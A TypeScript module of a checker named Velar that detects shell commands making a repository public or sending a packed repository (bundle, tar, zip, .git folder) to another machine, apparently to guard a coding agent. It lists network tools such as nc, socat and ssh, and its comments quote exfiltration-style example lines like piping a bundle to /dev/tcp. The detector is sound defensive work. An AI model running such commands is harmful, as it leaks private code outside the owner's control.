import fs from 'node:fs'
import path from 'node:path'
import { tarCall } from './bulk-env'
import { gitInvocation, positionals } from './coverage-rules'
import { folderOf, resolveFolder } from './git-state'
import { pipelines } from './listing'
import { dirOfWord, REPO_ROOT_DIR, type ShellCommand } from './shell-analysis'

/**
 * Code that leaves in other ways than `git push` (2026-12-25): a repository
 * made public, and a packed repository (git bundle, tar, zip, the `.git`
 * folder) sent to another machine. This machine itself is no other machine.
 * What a file is, is told by its name and by the commands on the line: Velar
 * does not read files.
 */

// ── repositories made public ────────────────────────────────────────────────

const PUBLIC_FIELD_RE = /^(?:private:?=false|visibility:?=["']?public["']?)$/i
const PRIVATE_FIELD_RE = /^(?:private:?=true|visibility:?=["']?(?:private|internal)["']?)$/i
/** The same in JSON or GraphQL: `{"private":false}`, `visibility: PUBLIC`. */
const PUBLIC_BODY_RE = /["']?\bprivate\\?["']?\s*:\s*false\b|["']?\bvisibility\\?["']?\s*:\s*\\?["']?public\b/i
const PRIVATE_BODY_RE = /["']?\bprivate\\?["']?\s*:\s*true\b|["']?\bvisibility\\?["']?\s*:\s*\\?["']?(?:private|internal)\b/i
const FREE_TEXT_FIELD_RE = /^(?:body|title|description|homepage|message|content|name)[:=]/i

/** What a call to the GitHub or GitLab API acts on. null = nothing that can be made public. */
function apiTarget(endpoint: string): 'new' | 'edit' | 'graphql' | 'gist' | null {
  // `gh api "$URL"`
  if (/^(?:\$|__VELAR_SUBST)/.test(endpoint)) return 'edit'
  const p = endpoint.replace(/[?#].*$/s, '').replace(/^\/+|\/+$/g, '')
  if (/^(?:user\/repos|orgs\/[^/]+\/repos|repos\/[^/]+\/[^/]+\/generate)$/i.test(p)) return 'new'
  if (/^(?:repos\/[^/]+\/[^/]+|repositories\/[^/]+|groups(?:\/[^/]+)?|projects(?:\/(?:user\/)?[^/]+)?(?:\/snippets(?:\/[^/]+)?)?|snippets(?:\/[^/]+)?)$/i.test(p)) return 'edit'
  if (/^graphql$/i.test(p)) return 'graphql'
  return /^gists(?:\/[^/]+)?$/i.test(p) ? 'gist' : null
}

/** The part of an address after the API's root: `https://api.github.com/repos/me/app` → `repos/me/app`. */
export const apiPath = (w: string): string | null => /(?:\bapi\.github\.com|\/api\/v[34]|\/api(?=\/graphql\b))\/([^\s"']*)/i.exec(w)?.[1] ?? null

export const HTTP_CLIENTS = new Set(['curl', 'wget', 'http', 'https', 'xh', 'xhs'])
const FIELD_FLAG_RE = /^(?:--(?:raw-)?field=|--(?:form|json|data|post-data|body-data)[\w-]*=|-[dfF](?=\w))/

function apiMakesPublic(target: 'new' | 'edit' | 'graphql' | 'gist', words: string[], method: string | undefined, sendsBody: boolean): boolean {
  if (/^(?:GET|HEAD)$/i.test(method ?? '')) return false
  const said = words.map((w) => w.replace(FIELD_FLAG_RE, '')).flatMap((w) => (/^[\w.-]+:?=[^&\s]*&/.test(w) ? w.split('&') : [w])).filter((w) => !FREE_TEXT_FIELD_RE.test(w))
  const isPublic = said.some((w) => PUBLIC_FIELD_RE.test(w) || PUBLIC_BODY_RE.test(w))
  if (target === 'gist') return said.some((w) => /^public:?=true$/i.test(w) || /["']?\bpublic\\?["']?\s*:\s*true\b/i.test(w))
  if (target === 'graphql') return words.some((w) => /\b(?:create|update|clone)\w*Repositor/i.test(w)) && (isPublic || said.some((w) => /^\w+=public$/i.test(w)))
  // A new repository on GitHub is public unless the call says otherwise.
  return isPublic || (target === 'new' && (sendsBody || method !== undefined) && !said.some((w) => PRIVATE_FIELD_RE.test(w) || PRIVATE_BODY_RE.test(w)))
}

/** `gh repo create --public`, `gh repo edit --visibility public`, `gh gist create --public`, the same through `gh api`, glab, and curl or another client to the API. */
export function makesCodePublic(c: ShellCommand): boolean {
  if (!HTTP_CLIENTS.has(c.name) && c.name !== 'gh' && c.name !== 'glab') return false
  const a = c.argv.slice(1)
  const valueOf = (re: RegExp, attached: RegExp) => a.flatMap((w, i) => (re.test(w) ? [a[i + 1] ?? ''] : attached.test(w) ? [w.replace(attached, '')] : []))[0]
  const method = valueOf(/^(?:-X|--method|--request)$/, /^(?:-X|--method=|--request=)(?=\w)/)
  if (HTTP_CLIENTS.has(c.name)) {
    const word = c.name === 'curl' || c.name === 'wget' ? undefined : a.find((w) => /^(?:GET|HEAD|POST|PUT|PATCH)$/.test(w))
    const asked = a.some((w) => /^(?:-G|--get)$/.test(w)) ? 'GET' : (method ?? word)
    const body = a.some((w) => /^(?:-[A-Za-z]*[dFT]|--(?:data|json|form|post-|body-|upload-file))/.test(w) || (word === undefined && c.name !== 'curl' && c.name !== 'wget' && /^[\w.-]+:?=/.test(w)))
    return a.some((w) => {
      const p = apiPath(w)
      const target = p === null ? null : apiTarget(p)
      return target !== null && apiMakesPublic(target, [...a, ...(/\?(.*)$/s.exec(p!)?.[1].split('&') ?? [])], asked, body)
    })
  }
  const words = positionals(c.argv, new Set(['-R', '--repo', '--hostname', '-X', '--method', '-H', '--header', '-f', '-F', '--field', '--raw-field', '--form', '-q', '--jq', '-t', '--template', '--input', '--cache', '-p', '--preview']))
  if (words[0] === 'api') {
    const endpoint = words[1] ?? ''
    const p = apiPath(endpoint) ?? endpoint
    const target = apiTarget(p)
    return target !== null && apiMakesPublic(target, [...a, ...(/\?(.*)$/s.exec(p)?.[1].split('&') ?? [])], method, a.some((w) => /^(?:-[fF]|--(?:raw-)?field|--form|--input)/.test(w)))
  }
  const [group, verb] = positionals(c.argv, new Set(['-R', '--repo', '--hostname']))
  if (!['repo', 'project', 'gist', 'snippet'].includes(group)) return false
  if (!['create', 'new', 'edit', 'update'].includes(verb)) return false
  return a.some(
    (w, i) =>
      /^--public(?:=(?:true|1|t))?$/i.test(w) ||
      /^--visibility=public$/i.test(w) ||
      ((w === '--visibility' || w === '-v') && /^public$/i.test(a[i + 1] ?? '')) ||
      (/^-[A-Za-z]*P/.test(w) && c.name === 'glab') ||
      (w === '-p' && c.name === 'gh' && group === 'gist'),
  )
}

// ── where an upload goes, and what it sends ─────────────────────────────────

interface Upload {
  files: string[]
  /** Sends what it reads on stdin. */
  stdin: boolean
  /** Sends whole folders as they are (scp, rsync). */
  folders?: string[]
  /** What it sends is told by `put x` commands (sftp, ftp, lftp). */
  script?: boolean
  /** The address is this machine. */
  local: boolean
}

/** Only this machine: `localhost`, `127.x`, `[::1]`. The host must be fixed text; the port may be a variable. */
function isLocalAddress(address: string): boolean {
  const authority = /^(?:[a-z][a-z0-9+.-]*:\/\/)?([^/?#]*)/i.exec(address)![1]
  return /^(?:localhost|[\w-]+\.localhost|127(?:\.\d{1,3}){3}|0\.0\.0\.0|\[::1\]|::1)(?::(?:\d+|\$\w+|\$\{\w+\}|\$))?$/i.test(authority)
}

/** `http_proxy=http://host …`, `$env:HTTP_PROXY = '…'`, another settings file: a request to localhost may go elsewhere. */
const REROUTING_VARIABLE = String.raw`(?:(?:https?|all|ftp|rsync)_proxy|CURL_HOME|WGETRC|RSYNC_RSH|RSYNC_CONNECT_PROG)`
const REROUTED_RES = [new RegExp(String.raw`\b${REROUTING_VARIABLE}=(?!["']{2}|[\s;&|]|$)`, 'i'), new RegExp(String.raw`\benv:[\\/]?${REROUTING_VARIABLE}\b`, 'i')]

const CURL_SHORT_VALUED = 'AbcCdDeEFhHKmoPQrtTuUwxXyYz'
const CURL_FILE_LONG = ['upload-file', 'form', 'data', 'data-ascii', 'data-binary', 'data-urlencode', 'data-raw', 'json', 'form-string', 'url-query']
/** Options that send the request to another place than the URL says. */
const CURL_REROUTES = ['proxy', 'proxy1.0', 'preproxy', 'socks4', 'socks4a', 'socks5', 'socks5-hostname', 'connect-to', 'resolve', 'config', 'unix-socket', 'abstract-unix-socket', 'doh-url', 'dns-servers']
/** Every other option with a value (curl 8.5, `curl --help all`). */
const CURL_OTHER_VALUED = (
  'alt-svc aws-sigv4 cacert capath cert cert-type ciphers connect-timeout continue-at cookie cookie-jar create-file-mode crlfile curves delegation dns-interface dns-ipv4-addr dns-ipv6-addr dump-header egd-file engine etag-compare etag-save ' +
  'expect100-timeout ftp-account ftp-alternative-to-user ftp-method ftp-port ftp-ssl-ccc-mode happy-eyeballs-timeout-ms header hostpubmd5 hostpubsha256 hsts interface ipfs-gateway keepalive-time keepalive-cnt key key-type krb libcurl limit-rate ' +
  'local-port login-options mail-auth mail-from mail-rcpt max-filesize max-redirs max-time netrc-file noproxy oauth2-bearer output output-dir parallel-max pass pinnedpubkey proto proto-default proto-redir proxy-cacert proxy-capath proxy-cert ' +
  'proxy-cert-type proxy-ciphers proxy-crlfile proxy-header proxy-key proxy-key-type proxy-pass proxy-pinnedpubkey proxy-service-name proxy-tls13-ciphers proxy-tlsauthtype proxy-tlspassword proxy-tlsuser proxy-user pubkey quote random-file range ' +
  'rate referer request request-target retry retry-delay retry-max-time sasl-authzid service-name socks5-gssapi-service speed-limit speed-time stderr telnet-option tftp-blksize time-cond tls-max tls13-ciphers tlsauthtype tlspassword tlsuser trace ' +
  'trace-ascii trace-config user user-agent variable write-out'
).split(' ')
const CURL_VALUED_LONG = [...CURL_FILE_LONG, ...CURL_REROUTES, 'url', ...CURL_OTHER_VALUED]
/** Switches whose name is the beginning of another option's. */
const CURL_SWITCHES = new Set(['head', 'netrc', 'parallel', 'ftp-ssl', 'ftp-ssl-ccc'])

/** The files behind `@name`, `name=@a;type=x`, `name=<a`. */
function atFiles(option: string, value: string): string[] {
  if (option === 'upload-file') return [value]
  if (option === 'data-raw' || option === 'form-string') return []
  if (option === 'form') {
    const m = /^[^=]*=[@<](.*)$/s.exec(value)
    return m ? m[1].split(',').map((f) => f.replace(/;(?:type|filename|headers|encoder)=.*$/s, '').replace(/^"|"$/g, '')) : []
  }
  const m = option === 'data-urlencode' || option === 'url-query' ? /^[^=@]*@(.+)$/s.exec(value) : /^@(.+)$/s.exec(value)
  return m ? [m[1]] : []
}

function curlUpload(a: string[]): Upload | null {
  const files: string[] = []
  const urls: string[] = []
  let rerouted = false
  let sends = false
  const take = (option: string, value: string | undefined) => {
    if (CURL_REROUTES.includes(option)) rerouted = true
    else if (option === 'url') urls.push(value ?? '')
    else if (CURL_FILE_LONG.includes(option) && value !== undefined) {
      const f = atFiles(option, value)
      files.push(...f)
      if (f.length > 0) sends = true
    }
  }
  const SHORT: Record<string, string> = { T: 'upload-file', F: 'form', d: 'data', x: 'proxy', K: 'config' }
  for (let i = 0; i < a.length; i++) {
    const w = a[i]
    if (w.startsWith('--')) {
      const eq = w.indexOf('=')
      const given = w.slice(2, eq < 0 ? undefined : eq)
      if (CURL_SWITCHES.has(given)) continue
      // curl accepts shortened names: `--upload-f`, `--data-bin`.
      const name = CURL_VALUED_LONG.includes(given) ? given : given.length > 2 ? CURL_VALUED_LONG.find((k) => k.startsWith(given)) : undefined
      if (name !== undefined) take(name, eq >= 0 ? w.slice(eq + 1) : a[++i])
      continue
    }
    if (w.startsWith('-') && w.length > 1) {
      for (let j = 1; j < w.length; j++) {
        if (!CURL_SHORT_VALUED.includes(w[j])) continue
        take(SHORT[w[j]] ?? w[j], j + 1 < w.length ? w.slice(j + 1) : a[++i])
        break
      }
      continue
    }
    urls.push(w)
  }
  if (!sends) return null
  const stdin = files.some((f) => f === '-' || f === '.')
  return { files: files.filter((f) => f !== '-' && f !== '.'), stdin, local: !rerouted && urls.length > 0 && urls.every(isLocalAddress) }
}

function wgetUpload(a: string[]): Upload | null {
  const files = a.flatMap((w, i) => {
    const m = /^--(?:post-f\w*|body-f\w*)(?:=(.*))?$/s.exec(w)
    return m ? [m[1] ?? a[i + 1] ?? ''] : []
  })
  if (files.length === 0) return null
  const urls = positionals(['wget', ...a], new Set(['-o', '-a', '-e', '-i', '-B', '-t', '-O', '-T', '-w', '-Q', '-P', '-U', '--post-file', '--body-file', '--header', '--method', '-S']))
  return { files, stdin: files.includes('-'), local: !a.some((w) => /^(?:-e|--execute|-i|--input-file)/.test(w)) && urls.length > 0 && urls.every(isLocalAddress) }
}

/** `host:path`, `user@host:path`, `rsync://host/x`, `host::module`; not `C:\x` and not `./a:b`. */
function remoteHost(w: string): string | null {
  const url = /^(?:scp|sftp|ftps?|rsync|ssh):\/\/(?:[^/@]*@)?(\[[^\]]*\]|[^/:]*)/i.exec(w)
  if (url) return url[1]
  const m = /^(?:[^/\\:@]*@)?(\[[^\]]*\]|[^/\\:]{2,}):/.exec(w)
  return m ? m[1] : null
}

const SCP_VALUED = new Set(['-c', '-D', '-F', '-i', '-J', '-l', '-o', '-P', '-S', '-X'])
const RSYNC_VALUED = new Set([
  '-e', '--rsh', '-f', '--filter', '--exclude', '--include', '--exclude-from', '--include-from', '--files-from', '-M', '--remote-option', '--rsync-path', '--port', '--password-file', '--bwlimit', '--backup-dir', '--suffix', '-T',
  '--temp-dir', '--compare-dest', '--copy-dest', '--link-dest', '--log-file', '--chmod', '--chown', '--timeout', '-B', '--block-size', '--max-size', '--min-size', '--partial-dir', '--out-format', '--info', '--debug',
])

/** `rsync --exclude .git`, `-C`. */
function leavesGitOut(c: ShellCommand): boolean {
  const a = c.argv.slice(1)
  return (
    c.name === 'rsync' &&
    a.some((w, i) => (/^--exclude(?:=|$)/.test(w) ? /^\/?\.git(?:\/|\*|\/\*\*)?$/.test(w.includes('=') ? w.slice(w.indexOf('=') + 1) : (a[i + 1] ?? '')) : w === '--cvs-exclude' || /^-[A-Za-z]*C/.test(w)))
  )
}

function copyUpload(c: ShellCommand): Upload | null {
  const words = positionals(c.argv, c.name === 'scp' ? SCP_VALUED : RSYNC_VALUED)
  const host = words.length > 1 ? remoteHost(words[words.length - 1]) : null
  if (host === null) return null
  const sources = words.slice(0, -1).filter((w) => remoteHost(w) === null)
  if (sources.length === 0) return null
  // `-o ProxyCommand=…`, `-J`, `-e "ssh -J …"`: through another machine.
  const rerouted = c.argv.some((w) => /^(?:-J|-o|-S|-F|-e|--rsh)/.test(w))
  return { files: sources, folders: leavesGitOut(c) ? [] : sources, stdin: false, local: !rerouted && isLocalAddress(host) }
}

const SSH_VALUED = new Set(['-b', '-c', '-D', '-E', '-e', '-F', '-I', '-i', '-J', '-L', '-l', '-m', '-O', '-o', '-p', '-Q', '-R', '-S', '-W', '-w'])
const NC_VALUED = new Set(['-w', '-p', '-s', '-q', '-i', '-X', '-x', '-I', '-O', '-T', '-V', '-W', '-m', '-e', '-c', '-g', '-G'])
const FTP_VALUED: Record<string, Set<string>> = {
  sftp: new Set(['-B', '-b', '-c', '-D', '-F', '-i', '-J', '-l', '-o', '-P', '-R', '-S', '-s', '-X']),
  lftp: new Set(['-c', '-e', '-f', '-p', '-u']),
  ftp: new Set(['-N', '-o', '-P', '-q', '-r', '-s', '-T', '-u']),
}

function uploadOf(c: ShellCommand): Upload | null {
  const a = c.argv.slice(1)
  switch (c.name) {
    case 'curl':
      return curlUpload(a)
    case 'wget':
      return wgetUpload(a) ?? curlUpload(a) // PowerShell's `wget -InFile` arrives as `-T`
    case 'scp':
    case 'rsync':
      return copyUpload(c)
    case 'sftp':
    case 'lftp':
    case 'ftp': {
      // No host here: the commands on stdin open one.
      const host = positionals(c.argv, FTP_VALUED[c.name])[0]
      return { files: [], stdin: false, script: true, local: host !== undefined && !a.some((w) => /^-(?:J|o|F|S)/.test(w)) && isLocalAddress(remoteHost(host) ?? host.replace(/^[^@]*@/, '')) }
    }
    case 'ssh': {
      const host = positionals(c.argv, SSH_VALUED)[0]
      return host === undefined ? null : { files: [], stdin: true, local: !a.some((w) => /^-(?:J|o|F|W)/.test(w)) && isLocalAddress(host.replace(/^[^@]*@/, '')) }
    }
    case 'nc':
    case 'ncat':
    case 'netcat': {
      const host = positionals(c.argv, NC_VALUED)[0]
      return { files: [], stdin: true, local: !a.some((w) => /^-[xX]|^--proxy/.test(w)) && host !== undefined && isLocalAddress(host) }
    }
    case 'socat': {
      const far = a.filter((w) => /^(?:tcp|udp|openssl|ssl|socks|proxy|sctp)/i.test(w))
      return far.length === 0 ? null : { files: a.flatMap((w) => /^(?:file|open|gopen):([^,]+)/i.exec(w)?.[1] ?? []), stdin: true, local: far.every((w) => isLocalAddress(w.replace(/^[^:]*:/, '').replace(/,.*$/, ''))) }
    }
    case 'http':
    case 'https':
    case 'xh':
    case 'xhs': {
      const files = a.flatMap((w) => /^[\w.-]*@(.+)$/.exec(w)?.[1] ?? [])
      const urls = positionals(c.argv).filter((w) => !/^(?:POST|PUT|PATCH)$/i.test(w) && !/^[\w.-]*@/.test(w) && !/=/.test(w))
      return { files, stdin: true, local: !a.some((w) => w.startsWith('--proxy')) && urls.length > 0 && urls.every((u) => isLocalAddress(u) || /^:\d*(?:\/|$)/.test(u)) }
    }
    default:
      return null
  }
}

/** The files and folders of `put x`, `mput *.zip`, `mirror -R .` anywhere on the line. */
function putsOf(text: string): string[] {
  const out: string[] = []
  for (const m of text.matchAll(/(?:^|[\s"';])(?:m?put|reput|send)[ \t]+((?:-\S+[ \t]+)*)([^\s"';|&]+)/g)) out.push(m[2])
  for (const m of text.matchAll(/(?:^|[\s"';])mirror[ \t]+([^"';|&\n]*)/g)) {
    const words = m[1].split(/\s+/).filter(Boolean)
    if (words.some((w) => /^(?:-[A-Za-z]*R|--reverse$)/.test(w))) out.push(words.find((w) => !w.startsWith('-')) ?? '.')
  }
  return out
}

// ── packed repositories ─────────────────────────────────────────────────────

/** `.git`, `.git/objects`, `project.git` (a bare repository). */
const GIT_FOLDER_RE = /(?:^|[\\/])[^\\/]*\.git(?:[\\/]|$)/i
const ARCHIVE_NAME_RE = /\.(?:bundle|tar|t(?:gz|bz2?|xz|zst|lz)|tar\.\w{1,4}|zip|7z|rar)$/i
/** Built files: sending them is a deployment, not a copy of the code. */
const BUILD_OUTPUT_RE = /^(?:[\w@-][\w@.-]*\/)*(?:dist|build|out|public|coverage|target|site|_site|\.next|\.output|storybook-static|package\.json|package-lock\.json|pnpm-lock\.yaml|yarn\.lock)(?:\/|$)/

const lastPart = (p: string) => p.replace(/[\\/]+$/, '').split(/[\\/]/).pop() ?? ''

interface Pack {
  /** The file it writes; null = its output. */
  file: string | null
  /** It holds built files only. */
  built: boolean
}

/** A path as seen from the project folder: `.` after `cd dist` is `dist`. */
function fromProject(p: string, c: ShellCommand, cwd: string | undefined): string {
  const absolute = /^(?:[\\/~$]|[A-Za-z]:)/.test(p)
  const slashes = (x: string) => x.replace(/\\/g, '/')
  let full = path.posix.normalize(slashes(absolute || c.dir === undefined ? p : `${c.dir ?? '$?'}/${p}`))
  for (const root of [REPO_ROOT_DIR, ...(cwd ? [slashes(cwd).replace(/\/+$/, '')] : [])]) if (full.startsWith(root + '/')) full = full.slice(root.length + 1)
  return full
}

/** What a command that packs files makes: tar -c, zip, 7z a, git bundle / archive, Compress-Archive. */
function packOf(c: ShellCommand, cwd: string | undefined): Pack | null {
  const a = c.argv.slice(1)
  const pack = (file: string | null | undefined, sources: string[]): Pack => ({
    file: file === undefined || file === null || /^(?:-|\/dev\/(?:stdout|fd\/1))$/.test(file) ? null : file,
    built: sources.length > 0 && sources.every((s) => !GIT_FOLDER_RE.test(s) && BUILD_OUTPUT_RE.test(fromProject(s, c, cwd))),
  })
  switch (c.name) {
    case 'tar':
    case 'bsdtar': {
      const t = tarCall(c)
      return t.create || t.append ? pack(t.file, t.sources.map((s) => (t.dir === '.' ? s : `${t.dir}/${s}`))) : null
    }
    case 'zip': {
      const words = positionals(['zip', ...a.filter((w) => w !== '-')], new Set(['-x', '-i', '-b', '-P', '-s', '-t', '-tt', '-n']))
      return a.includes('-') ? pack(null, words) : words.length > 0 ? pack(words[0], words.slice(1)) : null
    }
    case '7z':
    case '7za':
    case '7zz': {
      const words = a.filter((w) => !w.startsWith('-'))
      return words[0] === 'a' || words[0] === 'u' ? pack(a.includes('-so') ? null : words[1], words.slice(2)) : null
    }
    case 'compress-archive': {
      const after = (re: RegExp) => a.flatMap((w, i) => (re.test(w) ? [a[i + 1] ?? ''] : []))
      const words = positionals(c.argv, new Set(['-Path', '-DestinationPath', '-CompressionLevel', '-LiteralPath']))
      return pack(after(/^-d/i)[0] ?? words[1], [...after(/^-(?:p|l)/i), ...words.slice(0, 1)])
    }
    case 'cpio':
      return a.some((w) => /^-[A-Za-z]*o|^--create/.test(w)) ? pack(null, []) : null
    case 'git': {
      const g = gitInvocation(c)
      if (g?.sub === 'bundle' && g.rest[0] === 'create') return pack(positionals(['bundle', ...g.rest.slice(1)])[0], [])
      if (g?.sub === 'archive' && !g.rest.some((w) => w === '-l' || w === '--list')) {
        const o = g.rest.flatMap((w, i) => (w === '-o' || w === '--output' ? [g.rest[i + 1] ?? ''] : /^(?:--output=|-o)/.test(w) ? [w.replace(/^(?:--output=|-o)/, '')] : []))
        return pack(o[0], [])
      }
      return g?.sub === 'fast-export' || g?.sub === 'pack-objects' ? pack(null, []) : null
    }
    default:
      return null
  }
}

/** The last word is where the copy goes. */
const COPIERS = new Set(['cp', 'mv', 'ln', 'install', 'rsync', 'scp'])
/** Programs that write what they read under another name. */
const REWRITERS = new Set([...COPIERS, 'dd', 'openssl', 'gpg', 'age', 'base64', 'base32', 'xxd', 'split', 'gzip', 'pigz', 'xz', 'zstd', 'bzip2'])
const CLONE_VALUED = new Set(['-b', '--branch', '-o', '--origin', '-u', '--upload-pack', '-c', '--config', '--depth', '--reference', '--reference-if-able', '--separate-git-dir', '--template', '-j', '--jobs', '--filter', '--shallow-since', '--shallow-exclude', '--server-option', '--bundle-uri'])

/** Names (last part) on the line: files that hold a packed repository, folders with a repository in them, and archives of built files only. */
interface Named {
  packed: Set<string>
  folders: Set<string>
  built: Set<string>
}

function namedOnLine(commands: ShellCommand[], redirectWrites: string[], cwd: string | undefined): Named {
  const packed = new Set<string>()
  const folders = new Set<string>()
  const built = new Set<string>()
  for (const c of commands) {
    const g = gitInvocation(c)
    if (g?.sub === 'clone') {
      const [from, to] = positionals(['clone', ...g.rest], CLONE_VALUED)
      if (from !== undefined) folders.add(lastPart(to ?? from.replace(/[\\/]+$/, '').replace(/\.git$/, '')))
    }
    const p = packOf(c, cwd)
    if (!p) continue
    const into = p.built ? built : packed
    if (p.file !== null) into.add(lastPart(p.file))
    else for (const w of redirectWrites) into.add(lastPart(w))
  }
  const isPacked = (w: string) => packed.has(lastPart(w)) || GIT_FOLDER_RE.test(w) || (ARCHIVE_NAME_RE.test(w) && !built.has(lastPart(w)))
  // `mv x.bundle notes.txt`, `base64 x.tgz > a.txt`, `cp -r .git /tmp/g`
  for (let round = 0; round < 3; round++) {
    for (const c of commands) {
      if (!REWRITERS.has(c.name) || ((c.name === 'rsync' || c.name === 'scp') && copyUpload(c) !== null)) continue
      const given = c.name === 'rsync' ? positionals(c.argv, RSYNC_VALUED) : c.name === 'scp' ? positionals(c.argv, SCP_VALUED) : c.argv.slice(1)
      const words = given.map((w) => w.replace(/^(?:if|of)=/, '')).filter((w) => !w.startsWith('-'))
      const lastIsTarget = COPIERS.has(c.name) && words.length > 1 && !c.argv.some((w) => /^(?:-[A-Za-z]*t$|--target-directory)/.test(w))
      const from = lastIsTarget ? words.slice(0, -1) : words
      const to = [...(lastIsTarget ? words.slice(-1) : words), ...redirectWrites].map(lastPart)
      const into = from.some(isPacked) ? packed : COPIERS.has(c.name) && !leavesGitOut(c) && from.some((w) => folders.has(lastPart(w)) || holdsRepository(w, c, cwd)) ? folders : from.some((w) => built.has(lastPart(w))) ? built : null
      if (into) for (const w of to) into.add(w)
    }
  }
  return { packed, folders, built }
}

/** A folder with a repository in it, or directly below it. A project folder that cannot be looked at is taken for one. */
function holdsRepository(source: string, c: ShellCommand, cwd: string | undefined): boolean {
  const base = folderOf({ dir: dirOfWord(c, source) }, cwd)
  const isHere = /^(?:\.|\$PWD|\$\{PWD\}|\$VELAR_REPO_ROOT)[\\/]*\.?$/.test(source)
  if (base === null || !fs.existsSync(base)) return isHere
  const dir = resolveFolder(source, base)
  if (dir === null) return isHere
  if (fs.existsSync(path.join(dir, '.git')) || (fs.existsSync(path.join(dir, 'HEAD')) && fs.existsSync(path.join(dir, 'objects')))) return true
  try {
    return fs
      .readdirSync(dir, { withFileTypes: true })
      .slice(0, 300)
      .some((e) => e.isDirectory() && fs.existsSync(path.join(dir, e.name, '.git')))
  } catch {
    return false
  }
}

const isOutput = (c: ShellCommand) => c.stdinFromOutput === true || (c.origins ?? []).some((o) => o !== 'fixed' && o !== 'variable' && o !== 'temp-path' && o !== 'temp-child')

/** Programs that print what a file holds, as it is or encoded. */
const PRINTS_CONTENT = new Set([
  'cat', 'tac', 'bat', 'head', 'tail', 'dd', 'base64', 'base32', 'basenc', 'xxd', 'od', 'hexdump', 'uuencode', 'openssl', 'gpg', 'age', 'gzip', 'pigz', 'xz', 'zstd', 'bzip2', 'lz4', 'brotli', 'zcat', 'gunzip', 'xzcat', 'bzcat', 'zstdcat', 'pv', 'buffer', 'mbuffer', 'tee', 'tr', 'sed', 'awk',
])
/** Programs that name an archive on the line but do not print what is in it. */
const PRINTS_ABOUT = new Set([
  'ls', 'tar', 'bsdtar', 'unzip', 'zipinfo', 'zip', '7z', '7za', '7zz', 'file', 'stat', 'du', 'wc', 'cksum', 'md5sum', 'sha1sum', 'sha256sum', 'sha512sum', 'shasum', 'echo', 'printf', 'rm', 'mv', 'cp', 'ln', 'test', '[', '[[', 'mkdir', 'touch', 'chmod', 'basename', 'dirname', 'realpath', 'readlink', 'find', 'grep', 'egrep', 'rg', 'jq', 'git', 'cd', 'sort', 'compress-archive', 'expand-archive',
])
const extractsToOutput = (c: ShellCommand) =>
  ((c.name === 'tar' || c.name === 'bsdtar') && c.argv.some((w, i) => w === '--to-stdout' || (/^-[A-Za-z]*O/.test(w) && !w.startsWith('--')) || (i === 1 && /^[A-Za-z]*O[A-Za-z]*$/.test(w)))) || (c.name === 'unzip' && c.argv.some((w) => /^-[A-Za-z]*[pc]/.test(w)))

/** A packed repository, or a folder with a repository in it, goes to another machine. `text` is the whole line as written. */
export function sendsPackedRepository(commands: ShellCommand[], redirectWrites: string[], cwd: string | undefined, text: string): boolean {
  const uploads = commands.map(uploadOf)
  const rerouted = uploads.some((u) => u?.local) && REROUTED_RES.some((re) => re.test(text))
  const leaves = (u: Upload | null): u is Upload => u !== null && (!u.local || rerouted)
  // `cat x.bundle > /dev/tcp/host/9000`
  const toSocket = redirectWrites.some((w) => {
    const host = /^\/dev\/(?:tcp|udp)\/([^/]+)/.exec(w)?.[1]
    return host !== undefined && !isLocalAddress(host)
  })
  if (!toSocket && !uploads.some(leaves)) return false
  const { packed, folders, built } = namedOnLine(commands, redirectWrites, cwd)
  const isPacked = (file: string): boolean => {
    if (GIT_FOLDER_RE.test(file)) return true
    const name = lastPart(file)
    // `zip x.zip dist && zip x.zip .git`: it holds both.
    return packed.has(name) || (!built.has(name) && ARCHIVE_NAME_RE.test(name))
  }
  const isRepositoryFolder = (file: string, c: ShellCommand) => folders.has(lastPart(file)) || holdsRepository(file, c, cwd)
  const names = (c: ShellCommand) => (c.stdinFile !== undefined && isPacked(c.stdinFile)) || c.argv.slice(1).some((w) => !w.startsWith('-') && w.length < 4096 && isPacked(w.replace(/^if=/, '')))
  const packs = (c: ShellCommand) => {
    const p = packOf(c, cwd)
    return p !== null && p.file === null && !p.built
  }
  /** It prints a packed repository: for certain, or (into a pipe that is sent) perhaps. */
  const prints = (c: ShellCommand) => packs(c) || ((PRINTS_CONTENT.has(c.name) || extractsToOutput(c)) && names(c))
  const mayPrint = (c: ShellCommand) => prints(c) || (packOf(c, cwd) === null && uploadOf(c) === null && !PRINTS_ABOUT.has(c.name) && names(c))
  if (toSocket && commands.some(mayPrint)) return true
  const lines = pipelines(commands)
  /** What it prints also comes out at the end of its pipeline: not `cat x.tgz | tar xz`. */
  const comesOut = (c: ShellCommand) => {
    const stages = lines.find((s) => s.includes(c))!
    return stages.slice(stages.indexOf(c) + 1).every((s) => PRINTS_CONTENT.has(s.name) || s.name === 'cut')
  }
  for (const stages of lines) {
    for (const [i, c] of stages.entries()) {
      const u = uploads[commands.indexOf(c)]
      if (!leaves(u)) continue
      if (u.files.some(isPacked) || u.folders?.some((f) => isRepositoryFolder(f, c))) return true
      if (u.script && putsOf(text).some((f) => isPacked(f) || isRepositoryFolder(f, c))) return true
      if (u.stdin && (stages.slice(0, i).some(mayPrint) || (c.stdinFile !== undefined && isPacked(c.stdinFile)))) return true
      // `curl -d "$(base64 x.tgz)"`, `echo "$(base64 x.tgz)" | curl -d @-`
      if ((isOutput(c) || (u.stdin && stages.slice(0, i).some(isOutput))) && commands.some((o) => o !== c && prints(o) && comesOut(o))) return true
    }
  }
  return false
}
